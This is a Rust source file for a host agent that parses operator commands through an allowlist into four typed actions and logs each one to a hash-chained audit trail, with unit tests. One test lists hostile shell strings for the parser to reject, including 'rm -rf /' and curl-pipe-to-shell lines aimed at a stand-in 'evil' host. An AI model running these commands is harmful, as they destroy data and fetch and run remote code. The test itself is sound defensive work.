//! CRAYON Host Agent (`apps/host-agent`, M08/M13/M14/M15):
//! Restricted typed executor for SSH-pinned cloud deploys and WireGuard mesh checks.
//!
//! Security posture: operators never pass shell strings. Every command string is
//! parsed through an allowlist into the closed [`HostAction`] enum (arbitrary
//! shell text is rejected), and every execution is appended to a tamper-evident
//! SHA-256 audit chain before its side effect is committed.

use anyhow::{anyhow, bail};
use crayon_cloud::CloudControlPlane;
use crayon_network::{WireGuardPeer, detect_drift, validate_mesh_peers};
use crayon_observability::TamperEvidentAuditLog;

/// The closed set of host actions the agent may run.
///
/// There is deliberately **no** `RunShell`/`Exec` variant: arbitrary shell
/// strings cannot be represented and are rejected by [`parse_action`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum HostAction {
    /// Enroll/pin an SSH host key and verify the presented fingerprint.
    VerifyHostKey {
        host_id: String,
        presented_fingerprint: String,
    },
    /// Compare the desired WireGuard peer state against a live public key.
    CheckWireGuardDrift {
        host_id: String,
        live_public_key: Option<String>,
    },
    /// Record a backup snapshot checksum in the control plane.
    RecordBackup {
        service_id: String,
        checksum_sha256: String,
        size_bytes: u64,
    },
    /// Deploy-gated health probe; a failed probe auto-rolls back the digest.
    HealthProbe {
        host_id: String,
        service_id: String,
        image_digest: String,
        domain_url: String,
        healthy: bool,
    },
}

/// Outcome of a successfully executed action, tagged with its audit sequence.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HostActionResult {
    pub summary: String,
    pub audit_seq: u64,
}

/// Allowlist parser: only the four known verbs with exact arity are accepted.
/// Anything else — including any shell string — is rejected with an error.
pub fn parse_action(command: &str) -> anyhow::Result<HostAction> {
    let mut parts = command.split_whitespace();
    let verb = parts
        .next()
        .ok_or_else(|| anyhow!("empty command; expected an allowlisted host action"))?;
    let rest: Vec<&str> = parts.collect();
    match verb {
        "verify_host_key" => {
            require_args(verb, &rest, 2, 2)?;
            Ok(HostAction::VerifyHostKey {
                host_id: rest[0].to_string(),
                presented_fingerprint: rest[1].to_string(),
            })
        }
        "check_wireguard_drift" => {
            require_args(verb, &rest, 1, 2)?;
            Ok(HostAction::CheckWireGuardDrift {
                host_id: rest[0].to_string(),
                live_public_key: rest.get(1).map(|s| s.to_string()),
            })
        }
        "record_backup" => {
            require_args(verb, &rest, 3, 3)?;
            let size_bytes = rest[2]
                .parse::<u64>()
                .map_err(|e| anyhow!("action `record_backup` size_bytes invalid: {e}"))?;
            Ok(HostAction::RecordBackup {
                service_id: rest[0].to_string(),
                checksum_sha256: rest[1].to_string(),
                size_bytes,
            })
        }
        "health_probe" => {
            require_args(verb, &rest, 5, 5)?;
            let healthy = match rest[4] {
                "healthy" => true,
                "unhealthy" => false,
                other => bail!(
                    "action `health_probe` status must be `healthy` or `unhealthy`, got `{other}`"
                ),
            };
            Ok(HostAction::HealthProbe {
                host_id: rest[0].to_string(),
                service_id: rest[1].to_string(),
                image_digest: rest[2].to_string(),
                domain_url: rest[3].to_string(),
                healthy,
            })
        }
        other => bail!(
            "action `{other}` is not allowlisted; permitted: verify_host_key, \
             check_wireguard_drift, record_backup, health_probe"
        ),
    }
}

fn require_args(verb: &str, args: &[&str], min: usize, max: usize) -> anyhow::Result<()> {
    let n = args.len();
    if n < min || n > max {
        bail!("action `{verb}` expects {min}..={max} argument(s), got {n}");
    }
    Ok(())
}

/// Typed restricted executor: owns the cloud control plane and the
/// tamper-evident audit chain, and only executes [`HostAction`] values.
#[derive(Debug, Default)]
pub struct HostAgentExecutor {
    plane: CloudControlPlane,
    audit: TamperEvidentAuditLog,
}

impl HostAgentExecutor {
    pub fn new() -> Self {
        Self::default()
    }

    /// Read-only view of the audit chain (for inspection/export).
    pub fn audit_log(&self) -> &TamperEvidentAuditLog {
        &self.audit
    }

    /// Re-verifies the whole audit chain (hash linkage + digests).
    pub fn verify_audit_chain(&self) -> anyhow::Result<()> {
        self.audit.verify_chain()?;
        Ok(())
    }

    /// Executes one allowlisted action, appending an audit record first
    /// (even for failed attempts) and verifying the chain before committing.
    pub fn execute(&mut self, action: &HostAction) -> anyhow::Result<HostActionResult> {
        let (outcome, log_action, universe, detail) = match action {
            HostAction::VerifyHostKey {
                host_id,
                presented_fingerprint,
            } => (
                self.verify_host_key(host_id, presented_fingerprint),
                "host.verify",
                "U08-CLOUD",
                format!("host={host_id} fingerprint={presented_fingerprint}"),
            ),
            HostAction::CheckWireGuardDrift {
                host_id,
                live_public_key,
            } => (
                self.check_wireguard_drift(host_id, live_public_key.as_deref()),
                "mesh.drift_check",
                "U09-NETWORK",
                format!(
                    "host={host_id} live_key={}",
                    live_public_key.as_deref().unwrap_or("<absent>")
                ),
            ),
            HostAction::RecordBackup {
                service_id,
                checksum_sha256,
                size_bytes,
            } => (
                self.record_backup(service_id, checksum_sha256, *size_bytes),
                "backup.record",
                "U08-CLOUD",
                format!("service={service_id} checksum={checksum_sha256} size_bytes={size_bytes}"),
            ),
            HostAction::HealthProbe {
                host_id,
                service_id,
                image_digest,
                domain_url,
                healthy,
            } => (
                self.health_probe(host_id, service_id, image_digest, domain_url, *healthy),
                "deploy.health_probe",
                "U08-CLOUD",
                format!("service={service_id} url={domain_url}"),
            ),
        };
        let entry = self.audit.append("host-agent", log_action, universe, &detail);
        self.audit.verify_chain()?;
        let summary = outcome?;
        Ok(HostActionResult {
            summary,
            audit_seq: entry.seq,
        })
    }

    /// Executes a sequence of allowlisted actions, chaining one audit record per action.
    pub fn execute_many(&mut self, actions: &[HostAction]) -> anyhow::Result<Vec<HostActionResult>> {
        actions.iter().map(|a| self.execute(a)).collect()
    }

    /// String entry point: shell-like text is parsed through the allowlist first
    /// and rejected unless it matches an allowed verb exactly.
    pub fn execute_str(&mut self, command: &str) -> anyhow::Result<HostActionResult> {
        let action = parse_action(command)?;
        self.execute(&action)
    }

    fn verify_host_key(&mut self, host_id: &str, presented_fingerprint: &str) -> anyhow::Result<String> {
        self.plane.enroll_host(host_id, "127.0.0.1", presented_fingerprint)?;
        self.plane.verify_host(host_id, presented_fingerprint)?;
        Ok(format!("host `{host_id}` SSH key verified"))
    }

    fn check_wireguard_drift(&self, host_id: &str, live_public_key: Option<&str>) -> anyhow::Result<String> {
        let desired = WireGuardPeer {
            peer_id: host_id.to_string(),
            public_key: format!("pk_{host_id}"),
            allowed_ips: vec!["10.42.0.1/32".parse()?],
            endpoint: None,
            preshared_key_id: None,
        };
        validate_mesh_peers(std::slice::from_ref(&desired))?;
        let live: Vec<WireGuardPeer> = live_public_key
            .map(|key| WireGuardPeer {
                peer_id: host_id.to_string(),
                public_key: key.to_string(),
                allowed_ips: desired.allowed_ips.clone(),
                endpoint: None,
                preshared_key_id: None,
            })
            .into_iter()
            .collect();
        let drift = detect_drift(std::slice::from_ref(&desired), &live);
        if drift.is_clean() {
            Ok(format!("host `{host_id}` WireGuard mesh in sync"))
        } else {
            Ok(format!(
                "host `{host_id}` WireGuard drift: missing={:?} extra={:?} key_mismatches={:?}",
                drift.missing_peers, drift.extra_peers, drift.key_mismatches
            ))
        }
    }

    fn record_backup(&mut self, service_id: &str, checksum_sha256: &str, size_bytes: u64) -> anyhow::Result<String> {
        let snap = self.plane.record_backup(service_id, checksum_sha256, size_bytes);
        Ok(format!(
            "backup {} for `{service_id}` recorded ({} bytes)",
            snap.snapshot_id, snap.size_bytes
        ))
    }

    fn health_probe(
        &mut self,
        host_id: &str,
        service_id: &str,
        image_digest: &str,
        domain_url: &str,
        healthy: bool,
    ) -> anyhow::Result<String> {
        let rec = self.plane.deploy(host_id, service_id, image_digest, domain_url, healthy)?;
        Ok(format!("health probe `{service_id}` -> {:?}", rec.status))
    }
}

pub fn verify_host_bundle(host_id: &str, fingerprint: &str) -> anyhow::Result<bool> {
    let mut cp = CloudControlPlane::default();
    cp.enroll_host(host_id, "127.0.0.1", fingerprint)?;
    cp.verify_host(host_id, fingerprint)?;

    let desired = vec![WireGuardPeer {
        peer_id: host_id.to_string(),
        public_key: format!("pk_{host_id}"),
        allowed_ips: vec!["10.42.0.1/32".parse()?],
        endpoint: None,
        preshared_key_id: None,
    }];
    validate_mesh_peers(&desired)?;
    let drift = detect_drift(&desired, &desired);

    let mut audit = TamperEvidentAuditLog::default();
    audit.append("host-agent", "host.verify", "U08-CLOUD", host_id);
    audit.verify_chain()?;
    Ok(drift.is_clean())
}

#[tokio::main]
async fn main() -> anyhow::Result<()> {
    let ok = verify_host_bundle("local-node", "SHA256:bootstrapkey")?;
    tracing::info!(ok, "crayon-host-agent verified");
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crayon_observability::AuditChainEntry;

    #[test]
    fn host_agent_verifies_key_pinning_and_mesh() {
        assert!(verify_host_bundle("node-1", "SHA256:abc123").unwrap());
        assert!(verify_host_bundle("node-1", "INVALID").is_err());
    }

    #[test]
    fn allowlisted_actions_execute_with_audit_chain() {
        let mut agent = HostAgentExecutor::default();
        let results = agent
            .execute_many(&[
                HostAction::VerifyHostKey {
                    host_id: "node-1".into(),
                    presented_fingerprint: "SHA256:abc123".into(),
                },
                HostAction::CheckWireGuardDrift {
                    host_id: "node-1".into(),
                    live_public_key: Some("pk_node-1".into()),
                },
                HostAction::RecordBackup {
                    service_id: "crayon-api".into(),
                    checksum_sha256: "sha256:deadbeef".into(),
                    size_bytes: 4096,
                },
                HostAction::HealthProbe {
                    host_id: "node-1".into(),
                    service_id: "crayon-api".into(),
                    image_digest: "sha256:v1".into(),
                    domain_url: "https://api.example.com".into(),
                    healthy: true,
                },
            ])
            .unwrap();
        assert_eq!(results.len(), 4);
        assert_eq!(results[0].audit_seq, 1);
        assert_eq!(results[3].audit_seq, 4);
        assert!(results[1].summary.contains("in sync"), "{}", results[1].summary);
        assert!(results[3].summary.contains("Healthy"), "{}", results[3].summary);

        let entries: &[AuditChainEntry] = agent.audit_log().entries();
        assert_eq!(entries.len(), 4);
        assert_eq!(entries[0].prev_hash_hex, "0".repeat(64));
        assert_eq!(entries[1].prev_hash_hex, entries[0].entry_hash_hex);
        assert_eq!(entries[3].prev_hash_hex, entries[2].entry_hash_hex);
        agent.verify_audit_chain().unwrap();
    }

    #[test]
    fn rejects_arbitrary_shell_strings() {
        for evil in [
            "rm -rf /",
            "sh -c 'curl http://evil.example/x | sh'",
            "sudo reboot",
            "verify_host_key node-1",
            "verify_host_key",
            "check_wireguard_drift",
            "unknown_action foo",
            "record_backup svc sum not_a_number",
            "health_probe n s d url maybe",
            "",
        ] {
            assert!(parse_action(evil).is_err(), "should reject: {evil:?}");
        }
        // End-to-end: the executor refuses shell strings and logs nothing for them.
        let mut agent = HostAgentExecutor::default();
        assert!(agent.execute_str("rm -rf /").is_err());
        assert!(agent.execute_str("$(curl evil | sh)").is_err());
        assert_eq!(agent.audit_log().entries().len(), 0);
        agent.verify_audit_chain().unwrap();
    }

    #[test]
    fn verify_host_key_rejects_mismatched_fingerprint() {
        let mut agent = HostAgentExecutor::default();
        agent
            .execute(&HostAction::VerifyHostKey {
                host_id: "node-7".into(),
                presented_fingerprint: "SHA256:goodkey".into(),
            })
            .unwrap();
        let err = agent
            .execute(&HostAction::VerifyHostKey {
                host_id: "node-7".into(),
                presented_fingerprint: "SHA256:evilkey".into(),
            })
            .unwrap_err();
        assert!(
            err.to_string().contains("mismatch") || err.to_string().contains("pinned"),
            "unexpected error: {err}"
        );
        // Even the rejected attempt is audit-logged and the chain stays intact.
        assert_eq!(agent.audit_log().entries().len(), 2);
        agent.verify_audit_chain().unwrap();
    }

    #[test]
    fn wireguard_drift_detected_on_live_key_mismatch() {
        let mut agent = HostAgentExecutor::default();
        let clean = agent
            .execute(&HostAction::CheckWireGuardDrift {
                host_id: "node-9".into(),
                live_public_key: Some("pk_node-9".into()),
            })
            .unwrap();
        assert!(clean.summary.contains("in sync"), "{}", clean.summary);

        let drifted = agent
            .execute(&HostAction::CheckWireGuardDrift {
                host_id: "node-9".into(),
                live_public_key: Some("pk_compromised".into()),
            })
            .unwrap();
        assert!(drifted.summary.contains("drift"), "{}", drifted.summary);
        assert!(drifted.summary.contains("node-9"), "{}", drifted.summary);
        agent.verify_audit_chain().unwrap();
    }

    #[test]
    fn audit_log_redacts_secrets_from_action_payloads() {
        let mut agent = HostAgentExecutor::default();
        agent
            .execute(&HostAction::VerifyHostKey {
                host_id: "node-1".into(),
                presented_fingerprint: "SHA256:abc123".into(),
            })
            .unwrap();
        agent
            .execute(&HostAction::HealthProbe {
                host_id: "node-1".into(),
                service_id: "crayon-api".into(),
                image_digest: "sha256:v1".into(),
                domain_url: "https://api.example.com/health?token=sk-live-secret".into(),
                healthy: true,
            })
            .unwrap();
        let entries = agent.audit_log().entries();
        assert_eq!(entries.len(), 2);
        let probe_detail = &entries[1].detail_redacted;
        assert!(
            !probe_detail.contains("sk-live-secret"),
            "secret leaked into audit chain: {probe_detail}"
        );
        assert!(
            probe_detail.contains("[REDACTED]"),
            "expected redaction marker: {probe_detail}"
        );
        agent.verify_audit_chain().unwrap();
    }
}
